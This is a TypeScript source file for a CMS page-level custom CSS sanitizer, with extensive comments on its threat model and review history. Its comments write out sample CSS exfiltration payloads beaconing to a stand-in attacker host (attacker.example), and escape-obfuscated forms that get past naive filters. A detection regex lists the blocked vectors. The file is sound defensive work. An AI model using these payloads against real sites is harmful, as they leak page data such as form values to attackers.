// ===========================================
// PAGE-LEVEL CUSTOM CSS SANITIZER
// ===========================================
// Sanitizes CmsView.customCss (see docs/CMS_VARIATIONS_DESIGN.md and this
// field's own schema.prisma comment) — a raw, admin-authored CSS blob
// rendered into a real <style> element on every visitor's page. Unlike
// sanitizeCssLength/sanitizeCssUrl (hero-variants.ts / image-utils.ts, which
// each validate ONE scalar value against a strict allowlist regex), this
// field must hold arbitrary CSS rules/declarations by design — targeting any
// class name already on the page is the entire point. There is no practical
// allowlist for "valid CSS" short of a real parser, which would be
// disproportionate for this admin-only surface (the write path is gated by
// getSession()/getTenantContext() plus the master-lock guard, matching every
// other admin-authored CMS field in this codebase).
//
// INTENDED SCOPE, narrowed 2026-10-08 (Batch 9): page-UNIQUE decoration only
// — never shared template/section mechanics. A past hero incident happened because real shared hero
// CSS (height, heading-wrap spacing, CTA colors) had been living in exactly
// this field instead of a `CmsSectionPreset`'s own `styleOverrides` — zero
// classification, zero blast-radius protection. This sanitizer itself still
// accepts any valid CSS (it cannot tell "page-unique" from "should have been
// a preset" by content alone); that boundary is a convention, enforced by
// Task #120's migration of the shared hero rules out of customCss, not by
// this function.
//
// Two real vector classes, both rejected WHOLESALE (never partially
// stripped, matching sanitizeCssLength's own "absent or intact" convention —
// a sanitizer that surgically removes just the dangerous substring and
// passes the rest through is exactly the kind of partial defense a slightly
// different encoding of the same attack can slip past):
//   1. HTML-injection: closing the <style> tag early and injecting arbitrary
//      HTML/script after it (`</style`, `<script`).
//   2. CSS-native exfiltration/tracking: `url()` and `@import` can load an
//      external resource — a well-documented real technique is a CSS
//      attribute-selector rule (`input[value^="a"] { background:
//      url(https://attacker.example/?a) }`) that beacons page content to an
//      attacker-controlled host with no JavaScript involved at all, and
//      `@import url(...)` does the same for a whole external stylesheet.
//      Plus 2 legacy, IE/old-Firefox-only script-execution vectors
//      (`expression()`, `-moz-binding`, `behavior:`) dead in every current
//      browser but blocked anyway, matching this codebase's own email
//      sanitizer (packages/ordinatio-email/src/sanitize-email-html.ts's
//      sanitizeCss()) — the FIRST version of this comment claimed parity
//      with that function's protection scope while only actually
//      implementing 2 of its 5 vectors (`-moz-binding`/`behavior:`, missing
//      `url()`/`@import`/`expression()` entirely) — a real gap, caught by
//      independent review, not a documentation nit. This function's `url(`
//      block is deliberately BLANKET (every occurrence, not just http(s)/
//      data:/javascript:/vbscript: schemes like the email sanitizer's more
//      surgical strip-and-continue approach) — reject-whole-value doesn't
//      need scheme-specific precision the way a strip-and-continue sanitizer
//      does, and this field's real use cases (typography/spacing/color
//      tweaks on existing class names) have no legitimate need for url() at
//      all; a future page-level background-image use case is a deliberate,
//      separate expansion, not a default this field should allow.
// CRITICAL, ROUND-2 FIX (found by independent review, empirically confirmed
// exploitable, not theoretical): CSS allows backslash-hex escapes (`\75\72
// \6c` decodes to `url`) — every real browser's CSS parser decodes these
// before it ever sees "url(" as such, so testing the UNDECODED string
// against DANGEROUS_CSS_RE below let EVERY blocked vector through via this
// encoding (confirmed: `\75\72\6c(https://attacker.example/...)` passed the
// original regex completely unchanged). This is the exact same attack this
// codebase's own email sanitizer (packages/ordinatio-email/src/
// sanitize-email-html.ts's decodeCssEscapes()) already solved — its header
// comment names it explicitly: "Attackers use these to obfuscate URLs and
// @import directives." This file failed to copy that decode step when it
// first claimed parity with that function; see decodeCssEscapesForDetection
// below.
// ===========================================
// DEPENDS ON: (nothing — pure function)
// USED BY: templates/renderer.ts (renderPage, at the actual HTML-injection
//   point — sanitizing at render time, not at write time, so every render
//   path is protected regardless of how the value reached the database)
// ===========================================

/**
 * Sane upper bound on the field's length — defense-in-depth against a
 * pathological blob bloating every page render, not a response to any known
 * real page needing this much CSS. Also enforced at the write boundary
 * (view-patch.ts's Zod schema) so an oversized value is never persisted in
 * the first place; re-checked here too since this file's whole convention is
 * "sanitize at the point of injection, never trust the write path alone."
 */
export const PAGE_CUSTOM_CSS_MAX_LENGTH = 50_000;

// Matches close-tag injection and every vector named above, case-insensitively,
// and is always run on the escape-decoded text: a hex-obfuscated `url(` would
// pass on the raw string. `</style` is matched even when no tokenizer-valid
// character follows it, and `url(` / `@import` are blocked whatever their
// argument: a false rejection costs one small edit, a miss is an injection.
// image-set(), image(), cross-fade() and src() load a bare string like url(),
// so they are blocked too; the lookbehinds keep `background-image` and
// `font-src`-style names from matching.
const DANGEROUS_CSS_RE = /<\/style|<script|-moz-binding|behavior\s*:|@import|expression\s*\(|url\s*\(|(?<![\w])(?:-webkit-)?(?:image-set|cross-fade)\s*\(|(?<![\w-])(?:image|src)\s*\(/i;

/**
 * Decode CSS backslash escapes to their literal characters, SOLELY to
 * decide safe-or-not — never rendered (sanitizePageCustomCss always returns
 * the ORIGINAL, still-escaped string when a value passes; the `<style>`
 * ELEMENT this field renders into has no attribute-boundary for a decoded
 * character to break out of, unlike packages/ordinatio-email's
 * decodeCssEscapes(), which excludes a few characters for exactly that
 * attribute-context reason and is otherwise the same underlying technique).
 *
 * IMPLEMENTS THE FULL CSS Syntax Level 3 "consume an escaped code point"
 * algorithm — TWO branches, not one:
 *   1. 1-6 hex digits (optionally followed by one whitespace character) →
 *      that Unicode code point. (e.g. `\75\72\6c` → "url")
 *   2. Any OTHER single character → that literal character, verbatim.
 *      (e.g. `\u`, `\r`, `\l` each decode to their own plain letter — so
 *      `\u\r\l(` decodes to `url(` in every real CSS parser.)
 * A round-2 fix implemented ONLY branch 1 and was independently confirmed,
 * by direct execution, to still let branch-2-encoded vectors (`\u\r\l(...)`,
 * `@\i\m\p\o\r\t ...`) through completely unchanged — this is NOT a
 * theoretical gap, it was empirically reproduced. Implementing only one
 * branch of a two-branch spec algorithm was the root cause of that miss;
 * this rewrite implements both branches in the SAME regex pass rather than
 * patching them one at a time, since patching branch-by-branch is exactly
 * how the round-2 gap happened in the first place.
 */
function decodeCssEscapesForDetection(css: string): string {
  return css.replace(/\\([0-9a-fA-F]{1,6})\s?|\\([\s\S])/g, (match, hex: string | undefined, literal: string | undefined) => {
    if (hex !== undefined) {
      const codePoint = parseInt(hex, 16);
      // A malformed/out-of-range escape (e.g. a surrogate half, or a value
      // above the valid Unicode range) would throw inside
      // String.fromCodePoint — fail CLOSED (treat as the literal backslash-
      // digits text, which DANGEROUS_CSS_RE can still see and match against
      // if it happens to spell out a vector) rather than let a malformed-
      // input crash bubble out of what must stay a pure, always-safe-to-call
      // function.
      try {
        return String.fromCodePoint(codePoint);
      } catch {
        return match;
      }
    }
    // Branch 2: a backslash followed by any single non-hex-digit character
    // (including another backslash, a space, a letter, anything) decodes to
    // that literal character. `[\s\S]` (not `.`) matches a newline too,
    // matching the spec's "next input code point" with no exclusion — this
    // regex alternative only reaches this branch when branch 1's hex-digit
    // requirement already failed to match at this position, so the two
    // branches can never both consume the same backslash.
    return literal ?? match;
  });
}

/**
 * Validates a CmsView.customCss value before it's ever interpolated into a
 * <style> element. Returns the trimmed CSS text if safe, or `undefined` if
 * the value is absent, empty, oversized, or contains a rejected sequence —
 * `undefined` means "render as if this field were never set," never a
 * partial/best-effort render of an unsafe value. The DANGEROUS_CSS_RE check
 * runs against the escape-DECODED form (see decodeCssEscapesForDetection)
 * but returns the ORIGINAL trimmed string, never the decoded copy.
 */
export function sanitizePageCustomCss(value: unknown): string | undefined {
  if (typeof value !== 'string') return undefined;
  const trimmed = value.trim();
  if (trimmed.length === 0) return undefined;
  if (trimmed.length > PAGE_CUSTOM_CSS_MAX_LENGTH) return undefined;
  if (DANGEROUS_CSS_RE.test(decodeCssEscapesForDetection(trimmed))) return undefined;
  return trimmed;
}
